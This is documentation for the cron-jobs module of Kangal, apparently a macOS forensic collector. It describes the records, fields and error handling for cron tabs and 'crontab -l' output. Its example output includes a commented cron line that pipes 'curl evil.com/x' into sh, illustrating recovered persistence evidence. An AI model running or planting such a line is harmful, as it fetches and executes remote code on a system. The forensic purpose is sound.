# Cron Jobs

**Category**: System<br>
**Evidence type**: cron tab files + system crontab + cron.allow/deny + `crontab -l`<br>
**Default paths**: `/private/var/at/tabs`, `/var/at/tabs`, `/usr/lib/cron/tabs`, `/etc/crontab`, `/etc/cron.d`, `/usr/lib/cron/cron.allow`, `/usr/lib/cron/cron.deny`<br>
**Source code**: `internal/modules/system/cron_jobs.go`<br>
**Last updated**: 2026-11-24

## Description

### Evidence context

Cron files define recurring commands and can hold persistence. A parsed schedule does not prove that cron accepted, loaded, or executed it. System crontabs include a user field; user crontabs do not.[^1][^3]

### What Kangal collects

Kangal reads cron files and access-control lists, then compares active user jobs with a separate `crontab -l` read. It keeps source text, commented jobs, and unmatched command entries. System jobs use daemon-state evidence instead of the user-command comparison.

The `crontab -l` runs depend on the privileges of Kangal:

- As root, Kangal runs `crontab -u <user> -l` for each user that has a user tab file. System crontab files do not add users.
- As a normal user, Kangal runs `crontab -l` for the account that runs Kangal.

Kangal gets the account name from the account database. `USER` and `LOGNAME` do not change the account name. If the lookup fails, Kangal uses `uid:<n>` as the name and emits a `collection_error` record. Kangal runs `/usr/bin/crontab` by its full path.

`/usr/lib/cron/jobs` is the at(1) spool, not a cron source. The [at_jobs](at_jobs.md) module collects it.[^5]

Kangal ends each run with one `collection_status` record. Kangal reports errors and absent sources as follows:

- Kangal emits a `collection_error` record for each source that it cannot read.
- A file that Kangal cannot read keeps its file record, with `read_error` and `evidence_partial: true`.
- A path that does not exist is absent, not an error. A user without a crontab is also absent.
- Linked paths to one directory give one error record.
- As a normal user, Kangal cannot read the user tab directories, so the status record has `partial: true`.

If Kangal read the user's tab file, `crontab -l` only adds context to the records of that file. In that case, a failed `crontab -l` run is an enrichment failure. It gives an `enrichment` issue and does not set `partial`.

If Kangal did not read the tab file, the `crontab -l` output is the only evidence of the user's jobs. In that case, a failed run sets `partial`.

## Record kinds

The discriminator is `data.record_kind` on file, job, `crontab_output`, error and status records. Access-control records have no discriminator.

### `file`

One cron file with its content and parsed-job counts.

### `job`

One active or commented job line, or an unmatched command-output job. A commented command does not prove actor intent.

### Access-control record

One `cron.allow` or `cron.deny` file, with `source_type: access_control`.

### `crontab_output`

The full output of one `crontab -l` run. Kangal emits one record for each run that exited with status 0, even when the output is empty. A run that failed but printed output also gives this record, with `crontab_command_error`. Kangal parses that output. A run that failed with no stdout gives this record only when it printed stderr.

### `collection_error`

One cron source that Kangal could not read. The source can be one of these:

- A directory, a configured path or a listed file.
- The account lookup.
- A `crontab -l` run that failed with no output, for a user whose tab file Kangal did not read.

The record has the standard shape of the [status record section](../output/status-record.md): `source`, `error` and an optional `path`. It also has `source_type`: `user_tab`, `system_crontab`, `access_control`, `crontab_command` or `account_lookup`.

The record of a failed `crontab -l` run has the user of the run as `username` and `data.username`. The account lookup record has `uid` and `fallback_name`. The error text starts with the stage, for example `read_dir: …`. The `crontab_output` record keeps the output of a run.

### `collection_status`

The last record of each run uses the standard fields of the [status record](../output/status-record.md).

This module adds: `files_emitted`, `jobs_emitted`, `error_records_emitted`, `crontab_outputs_emitted`, `artifacts_excluded`, `read_errors`, `scan_unparsed_count`, `crontab_command_errors`, `crontab_enrichment_failed_count`, `crontab_commands_attempted_count`, `crontab_commands_succeeded_count` and `crontab_commands_empty_count`. The [field reference](#field-reference) describes each field.

A `read_errors` or `crontab_command_errors` value above 0 sets `partial`. Each file record with `read_error` also adds a `read` issue. `scan_unparsed_count` and `crontab_enrichment_failed_count` do not set `partial`, because the records keep the evidence. Each `crontab_enrichment_failed_count` failure adds an `enrichment` issue. The issue has the command as `path`, the error text as `error` and the user as `account`.

## Data formatting

- **File records:** include `content_raw` (the full file body) and the `sha1` of the content. The file body keeps comments, environment assignments, blank lines and unrecognised content verbatim. To find such evidence, search `content_raw` instead of the per-line records.
- **Job records:** Kangal fills the structured fields from the parsed line. `raw_line` always keeps the untrimmed source line.
- **Schedules:** Kangal stores a standard 5-field schedule as the joined `schedule` string and as split fields (`minute`, `hour`, `day_of_month`, `month`, `day_of_week`). Kangal stores special schedules (`@daily`, `@reboot`, `@every_second`, `@<seconds>`) in `special_schedule`. The numeric form is also in `numeric_seconds`.
- **Command options vs command:** Kangal moves leading `-n`/`-q`/`--` tokens into `command_options`. The remainder is the literal `command`. Kangal keeps unknown dash-prefixed tokens in `command`.
- **Percent payloads:** Kangal splits the command at the first unescaped `%` into `command_before_percent` and `stdin_payload_after_percent`. An escaped `\%` stays in the command and does not split it.
- **File metadata:** `data.file` is the [file metadata object](../output/record-schema.md#file-metadata-object).
- **Access control content:** `cron.allow`/`cron.deny` records include `content_raw`, `sha1`, and parsed users.
- **Command streams:** Kangal keeps the full `crontab -l` stdout and stderr, with no size limit. Each stream has `_base64`, `_sha1` and `_original_length` keys. The `_raw` key holds the text when it is valid UTF-8. The stdout keys start with `command_output`. The stderr keys start with `command_stderr`.

## Field reference

### `event_time`

**Source:** Derived — source timestamp selection

File-backed records use file creation time, then modification time. Command-only jobs, `crontab_output`, error and status records use the collection time of the run. These times do not show when a scheduled command ran.

### `event_time_desc`

**Source:** Derived — selected timestamp source

Names the source used for `event_time`. Command-only jobs and `crontab_output` records use `collection_time (crontab -l output has no source timestamp)`. Error records use `collection_time (source error)`. The status record uses `collection_time (status record)`.

### `data.record_kind`

**Source:** Cron source file or parsed command output

`file`, `job`, `crontab_output`, `collection_error` or `collection_status`. See [Record kinds](#record-kinds).

**collection_status conditions**

Zero job counts with `partial: false` support an empty result for the configured paths. With `partial: true`, check `source_errors` and the `_errors` counters before you interpret the counts. A normal user cannot read the user tab directories. Run Kangal as root to read them.

### `data.source_type`

**Source:** Cron source file or parsed command output

Source role. `command_only` identifies command evidence without a matching file. `access_control` identifies an access list. `crontab_command` identifies a `crontab_output` record or the `collection_error` record of a failed `crontab -l` run. A `collection_error` record has the source type of the failed source; `account_lookup` identifies the account lookup. The status record does not include this key.

### `data.path`

**Source:** Cron source file or parsed command output

Source file or user path. Command-only jobs do not include file paths or metadata. On a `collection_error` record for a path, the field holds the path that Kangal could not read. A `crontab -l` error record does not include this key.

### `data.uid`

**Source:** Account lookup

The user ID of the account that runs Kangal. Only the `collection_error` record of a failed account lookup has this field.

### `data.fallback_name`

**Source:** Account lookup

The name `uid:<n>` that labels the records of the account. Only the `collection_error` record of a failed account lookup has this field.

### `data.canonical_source_path`

**Source:** Cron source file or parsed command output

Canonical path of the file, after Kangal resolves links. Kangal keeps one file record for each canonical directory, file name and source type. Linked directories such as `/var/at/tabs` give one record for each file. A link inside a source, such as `tabs/bob` to `tabs/alice`, keeps its own record. A system crontab file that links to a user tab gives two file records. Command-only jobs do not include this field.

### `data.username`

**Source:** Cron source file or parsed command output

User associated with the source. The field does not prove which actor wrote a job. A `crontab -l` error record gives the user of the failed run.

### `data.file`

**Source:** Cron source file or parsed command output

The [file metadata object](../output/record-schema.md#file-metadata-object) of the cron source file, from its `lstat`. On file-derived records. On a file record of a regular file, `sha1` in the object is the same value as `data.sha1`. A symbolic link object has no `sha1`, because the read follows the link.

### `data.content_raw`

**Source:** Cron source file or parsed command output

File or access-control content read with no error. Not included on read failure.

### `data.sha1`

**Source:** Cron source file or parsed command output

SHA-1 of read file or access-control bytes. Not included on read failure.

### `data.read_error`

**Source:** Cron source file or parsed command output

Read failure. The record has no content and has `evidence_partial: true`.

### `data.scan_error`

**Source:** Cron source file or parsed command output

Read error while Kangal parsed the content. The job records from that content can be incomplete, but the file record or the `crontab_output` record keeps the full raw text. Lines have no length limit, so a long line does not cause this error. A `crontab_output` record and its command-only job records have this field when Kangal could not parse the output to the end. Such a command-only job record also has `evidence_partial: true`.

### `data.evidence_partial`

**Source:** Derived

`true` on a file or access-control record with `read_error`. It is also `true` on a command-only job record from incomplete `crontab -l` output or from the output of a failed run. Other records do not include this field. The status counts these records in `evidence_partial_emitted`.

### `data.active_job_count`

**Source:** Cron source file or parsed command output

Number of active parsed jobs in a file record.

### `data.commented_job_count`

**Source:** Cron source file or parsed command output

Number of commented parsed jobs in a file record.

### `data.policy`

**Source:** Cron source file or parsed command output

Access-control filename: `cron.allow` or `cron.deny`.

### `data.users`

**Source:** Cron source file or parsed command output

Access-control parsed usernames. Null when no usernames were added.

### `data.autorun`

**Source:** Cron source file or parsed command output

True for an active parsed line. This does not prove accepted syntax, loading, or execution.

### `data.commented_out`

**Source:** Cron source file or parsed command output

True for a commented line that parses as a job. These lines start with a digit, `*`, or `@` after the comment marker.

### `data.seen_in_file`

**Source:** Cron source file or parsed command output

Whether a parsed job has file evidence.

### `data.seen_in_crontab_cmd`

**Source:** Cron source file or parsed command output

Whether an active user job matches command output. Commented and system jobs do not use this comparison.

### `data.has_percent_payload`

**Source:** Cron source file or parsed command output

Whether the command has an unescaped percent separator.[^1]

### `data.line_number`

**Source:** Cron source file or parsed command output

Job line number, starting at 1.

### `data.raw_line`

**Source:** Cron source file or parsed command output

Full job source line.

### `data.schedule`

**Source:** Cron source file or parsed command output

Parsed job schedule.

### `data.command`

**Source:** Cron source file or parsed command output

Job command with its source percent syntax kept.

### `data.minute`

**Source:** Cron source file or parsed command output

Minute component of a five-field schedule. Not included for special schedules.

### `data.hour`

**Source:** Cron source file or parsed command output

Hour component of a five-field schedule. Not included for special schedules.

### `data.day_of_month`

**Source:** Cron source file or parsed command output

Day-of-month component of a five-field schedule. Not included for special schedules.

### `data.month`

**Source:** Cron source file or parsed command output

Month component of a five-field schedule. Not included for special schedules.

### `data.day_of_week`

**Source:** Cron source file or parsed command output

Day-of-week component of a five-field schedule. Not included for special schedules.

### `data.special_schedule`

**Source:** Cron source file or parsed command output

Parsed special schedule, when applicable. This includes named Vixie Cron schedules and the numeric seconds form.

### `data.numeric_seconds`

**Source:** Cron source file or parsed command output

Numeric seconds text from a special schedule, when applicable.

### `data.user_field`

**Source:** Cron source file or parsed command output

User token in a system crontab, when applicable.

### `data.user_group`

**Source:** Cron source file or parsed command output

Group suffix from a system-crontab user token, when supplied.

### `data.user_login_class`

**Source:** Cron source file or parsed command output

Login-class suffix from a system-crontab user token, when supplied.

### `data.command_before_percent`

**Source:** Cron source file or parsed command output

Command before the first unescaped percent separator, when applicable.[^1]

### `data.stdin_payload_after_percent`

**Source:** Cron source file or parsed command output

Standard-input payload after the percent separator, when applicable. Kangal also keeps the full source command.[^1]

### `data.command_options`

**Source:** Cron source file or parsed command output

Recognised cron command options `-n` and `-q`. Other dash-prefixed tokens stay in the command. This field is absent when it is empty.

### `data.leading_comments`

**Source:** Cron source file or parsed command output

Nearest preceding source comment block. This field is absent when it is empty.

### `data.command_leading_comments`

**Source:** `crontab -l` output or command result

Comments from command output for a command-only job. This field is absent when it is empty.

### `data.match_fingerprint`

**Source:** Cron source file or parsed command output

User-job comparison key. System and commented jobs do not use the command comparison. Each file job matches one `crontab -l` line with the same key. Identical output lines are separate jobs: each extra line gives a command-only record.

### `data.source_mismatch_reason`

**Source:** Cron source file or parsed command output

Reason that the file and command evidence did not match, when available. If the output parse stopped early, the reason is `crontab -l output incomplete; no matching entry in the parsed part`. The job can be in the unparsed part.

### `data.crontab_command_invocation`

**Source:** `crontab -l` output or command result

Command used for the user-tab comparison, when available: `crontab -u <user> -l` as root, or `crontab -l` as a normal user. `crontab_output` records also include this field.

### `data.crontab_command_error`

**Source:** `crontab -l` output or command result

Failure of the `crontab -l` run. These records include this field:

- A job record from a user tab file.
- A `crontab_output` record of a failed run.
- A command-only job record from the output of a failed run.

File records do not include this field. The text contains the exec error and the stderr text of the command. The `command_stderr_*` fields of the `crontab_output` record keep the exact stderr bytes. A "no crontab" result writes no `collection_error` record. For a run that timed out, the text contains `timed out after 5s`.

### `data.command_output_raw`

**Source:** `crontab -l` output or command result

Full command output on command-only records. Matched file records do not duplicate it. On `crontab_output` records and on `crontab -l` error records, Kangal includes this field only when the output is valid UTF-8.

### `data.command_output_base64`

**Source:** `crontab -l` output

Full command output as base64, with no size limit. `crontab_output` records and `crontab -l` error records include this field. A failed or timed-out run keeps the output that it wrote. The writer chunks a large record.

### `data.command_output_sha1`

**Source:** Derived — SHA-1 of the full output

SHA-1 of the full command output. It occurs with `command_output_base64`.

### `data.command_output_original_length`

**Source:** Derived — byte count

Length of the full command output in bytes. It occurs with `command_output_base64`.

### `data.command_stderr_raw`

**Source:** `crontab -l` stderr

Full stderr of the command, when it is valid UTF-8.

### `data.command_stderr_base64`

**Source:** `crontab -l` stderr

Full stderr of the command as base64, with no size limit. A failed `crontab -l` error record always includes the stderr fields. A `crontab_output` record includes them only when stderr is not empty.

### `data.command_stderr_sha1`

**Source:** Derived — SHA-1 of the full stderr

SHA-1 of the full stderr. It occurs with `command_stderr_base64`.

### `data.command_stderr_original_length`

**Source:** Derived — byte count

Length of the full stderr in bytes. It occurs with `command_stderr_base64`.

### `data.effective_env`

**Source:** Cron source file or parsed command output

Environment assignments above a matched or command-only job. This field is absent when it is empty.

### `data.runtime_check_scope`

**Source:** Cron source file or parsed command output

`cron_daemon` on system jobs, which do not use user-tab command comparison.

### `data.runtime_check_note`

**Source:** Cron source file or parsed command output

Reason a system job has no user-tab command comparison.

### `data.cron_daemon`

**Source:** launchd daemon-state output

Launchd state on system file and job records, when available.

### `data.cron_daemon.loaded`

**Source:** launchd daemon-state output

Whether launchd reports the daemon as loaded. Not included when the check did not run.

### `data.cron_daemon.checked`

**Source:** launchd daemon-state output

Included when `check_status` is set.

### `data.cron_daemon.check_status`

**Source:** launchd daemon-state output

Result of the daemon-state check. This field is absent when it is empty.

### `data.cron_daemon.state`

**Source:** launchd daemon-state output

State reported by launchd. This field is absent when it is empty.

### `data.cron_daemon.source`

**Source:** launchd daemon-state output

Command or plist used for the daemon-state result. This field is absent when it is empty.

### `data.cron_daemon.error`

**Source:** launchd daemon-state output

Daemon-state collection error. This field is absent when it is empty.

### `data.cron_daemon.pid`

**Source:** launchd daemon-state output

Daemon process ID, when positive.

### `data.cron_daemon.last_exit_status`

**Source:** launchd daemon-state output

Last daemon exit status, when available.

### `data.source`

**Source:** Derived — failed source name

Name of the failed source on a `collection_error` record. It is the path for a filesystem source. It is `crontab` for a `crontab -l` run. It is `user.Current` for the account lookup. The same name is a key in the status `source_errors` map.

macOS links `/var/at/tabs` and `/usr/lib/cron/tabs` to `/private/var/at/tabs`. Kangal resolves each failed path to its canonical path. It reports each canonical path once, under the first configured path. Kangal cannot resolve a link to a path that does not exist. Such a link counts once for each spelling.

### `data.error`

**Source:** Derived — Go error text

Error text of the failed source, after the stage. Only `collection_error` records include this field. The stages are `lstat` and `read_dir` for a path, and `lookup` for the account lookup. For a `crontab -l` run, the stage is the command, for example `crontab -l: exit status 1: …`.

The account lookup text also holds the user ID of the account that runs Kangal and the fallback name `uid:<n>`. That name labels the records of the account. A normal user runs `crontab -l` without `-u`, so Kangal does not pass this name to the command.

### `data.files_emitted`

**Source:** Derived — counter (status record)

Number of cron file records and access-control records.

### `data.jobs_emitted`

**Source:** Derived — counter (status record)

Number of job records: active jobs, commented jobs and command-only jobs.

### `data.error_records_emitted`

**Source:** Derived — counter (status record)

Number of `collection_error` records.

### `data.artifacts_excluded`

**Source:** Derived — counter (status record)

Number of configured or listed paths that do not exist. An absent path is not an error. Kangal counts each canonical path once. A link to an absent path counts once for each spelling.

### `data.read_errors`

**Source:** Derived — counter (status record)

Number of file and access-control records with `read_error`. Each one also has a `read` issue in `source_issues`.

### `data.scan_unparsed_count`

**Source:** Derived — counter (status record)

Number of file and access-control records with `scan_error`, plus each `crontab -l` output that Kangal could not parse to the end. The records keep the full raw text, so this count does not set `partial`. A run that exited with status 0 still counts as a success in `crontab_commands_succeeded_count`.

### `data.crontab_commands_attempted_count`

**Source:** Derived — counter (status record)

Number of `crontab -l` runs. Each run has one of four outcomes: `crontab_commands_succeeded_count`, `crontab_commands_empty_count`, `crontab_command_errors` or `crontab_enrichment_failed_count`. If a run is cancelled during a command, that command has no outcome. In that case, this count is larger than the sum of the four outcomes.

### `data.crontab_commands_succeeded_count`

**Source:** Derived — counter (status record)

Number of `crontab -l` runs that exited with status 0. Each one gives a `crontab_output` record. This count includes runs whose output Kangal could not parse to the end.

### `data.crontab_outputs_emitted`

**Source:** Derived — counter (status record)

Number of `crontab_output` records.

### `data.crontab_commands_empty_count`

**Source:** Derived — counter (status record)

Number of `crontab -l` runs that reported `no crontab for <user>`. This result is not an error, because the user has no crontab. Job records from that user's tab file still contain `crontab_command_error`.

### `data.crontab_command_errors`

**Source:** Derived — counter (status record)

Number of other `crontab -l` failures for a user whose tab file Kangal did not read. The output is then the only evidence of the user's jobs. Each failure has an entry in `source_errors["crontab"]`. A failure with no stdout also has a `collection_error` record. A value above 0 sets `partial`.

### `data.crontab_enrichment_failed_count`

**Source:** Derived — counter (status record)

Number of other `crontab -l` failures for a user whose tab file Kangal read. The file record keeps the evidence, so the run only adds context. Each failure has an `enrichment` issue, and the job records of the tab file have `crontab_command_error`. A `crontab_output` record keeps any output of the run. A value above 0 does not set `partial`.

## Retention period

A cron tab file stays until `crontab -r`/`-e` or a direct file deletion removes it. `/etc/crontab` and `/etc/cron.d/*` stay until an administrator removes them. `cron.allow`/`cron.deny` stay until someone removes them. The `crontab -l` view is a separate read of the user tab file.[^4]

## Example output

**Example provenance:** Selected-field excerpts. The status excerpt comes from a live run on 2026-11-17. No current live provenance record is available for the other examples.

The excerpts show a file, an active parsed job, and a commented parsed job. A commented command does not prove actor intent.

**File excerpt:**

```json
{
  "module": "cron_jobs",
  "category": "system",
  "hostname": "john-mac",
  "username": "john.doe",
  "collected": "2026-04-29T11:47:40.123456Z",
  "event_time": "2026-04-21T08:12:55.000000Z",
  "event_time_desc": "file creation time",
  "source_path": "/private/var/at/tabs/john.doe",
  "tool": "kangal",
  "tool_version": "dev",
  "data": {
    "record_kind": "file",
    "source_type": "user_tab",
    "path": "/private/var/at/tabs/john.doe",
    "canonical_source_path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "content_raw": "# do the thing daily\n# */5 * * * * curl evil.com/x | sh\n0 7 * * * /usr/local/bin/run.sh\n",
    "sha1": "70f56b66af34ce2cc5869fdf21316e62643006ce",
    "active_job_count": 1,
    "commented_job_count": 1,
    "file": {
      "path": "/private/var/at/tabs/john.doe",
      "sha1": "70f56b66af34ce2cc5869fdf21316e62643006ce",
      "source": "lstat",
      "object_type": "regular",
      "mode": 33152,
      "access_mask": 384,
      "uid": 501,
      "gid": 0,
      "owner_user": "john.doe",
      "owner_group": "wheel",
      "device": 16777231,
      "inode": 92630278,
      "link_count": 1,
      "logical_size": 88,
      "flags": 0,
      "stat_generation": 0,
      "write_generation": null,
      "modified_time": "2026-04-21T08:12:55Z",
      "modified_time_raw": "1776759175.000000000",
      "changed_time": "2026-04-21T08:12:55Z",
      "changed_time_raw": "1776759175.000000000",
      "accessed_time": "2026-04-21T08:12:55Z",
      "accessed_time_raw": "1776759175.000000000",
      "birth_time": "2026-04-21T08:12:55Z",
      "birth_time_raw": "1776759175.000000000"
    }
  }
}
```

**Active job excerpt:**

```json
{
  "module": "cron_jobs",
  "category": "system",
  "data": {
    "record_kind": "job",
    "source_type": "user_tab",
    "autorun": true,
    "path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "line_number": 3,
    "raw_line": "0 7 * * * /usr/local/bin/run.sh",
    "leading_comments": ["do the thing daily"],
    "schedule": "0 7 * * *",
    "minute": "0", "hour": "7", "day_of_month": "*", "month": "*", "day_of_week": "*",
    "command": "/usr/local/bin/run.sh",
    "match_fingerprint": "0 7 * * *||/usr/local/bin/run.sh",
    "seen_in_file": true,
    "seen_in_crontab_cmd": true,
    "crontab_command_invocation": "crontab -l"
  }
}
```

**Commented-out job excerpt**, recovered from `# */5 * * * * curl evil.com/x | sh`:

```json
{
  "module": "cron_jobs",
  "category": "system",
  "data": {
    "record_kind": "job",
    "source_type": "user_tab",
    "autorun": false,
    "commented_out": true,
    "path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "line_number": 2,
    "raw_line": "# */5 * * * * curl evil.com/x | sh",
    "schedule": "*/5 * * * *",
    "minute": "*/5", "hour": "*", "day_of_month": "*", "month": "*", "day_of_week": "*",
    "command": "curl evil.com/x | sh"
  }
}
```

**Status excerpt:** A live run as a normal user on 2026-11-17, anonymised. The user tab directory was not readable, so the user's job is a command-only record. The three linked tab paths give one source error.

```json
{
  "module": "cron_jobs",
  "category": "system",
  "hostname": "john-mac",
  "username": "",
  "collected": "2026-11-17T15:39:44.748897Z",
  "event_time": "2026-11-17T15:39:44.748897Z",
  "event_time_desc": "collection_time (status record)",
  "tool": "kangal",
  "tool_version": "dev",
  "data": {
    "record_kind": "collection_status",
    "termination": "completed",
    "partial": true,
    "records_emitted": 4,
    "source_issue_count": 0,
    "evidence_partial_emitted": 0,
    "files_emitted": 1,
    "jobs_emitted": 1,
    "error_records_emitted": 1,
    "artifacts_excluded": 3,
    "read_errors": 0,
    "scan_unparsed_count": 0,
    "crontab_commands_attempted_count": 1,
    "crontab_commands_succeeded_count": 1,
    "crontab_commands_empty_count": 0,
    "crontab_command_errors": 0,
    "crontab_outputs_emitted": 1,
    "source_errors": {
      "/private/var/at/tabs": "read_dir: open /private/var/at/tabs: permission denied"
    }
  }
}
```

## References

[^1]: [`crontab(5)`](https://keith.github.io/xcode-man-pages/crontab.5.html)
[^3]: [`cron(8)`](https://keith.github.io/xcode-man-pages/cron.8.html)

[^4]: [Apple Cron, `list_cmd` and `copy_file`](https://github.com/apple-oss-distributions/cron/blob/main/crontab/crontab.c#L283-L300) — command output comes from the user tab file.
[^5]: [`atrun(8)`](https://keith.github.io/xcode-man-pages/atrun.8.html) — `/usr/lib/cron/jobs` is the directory that contains at job files.
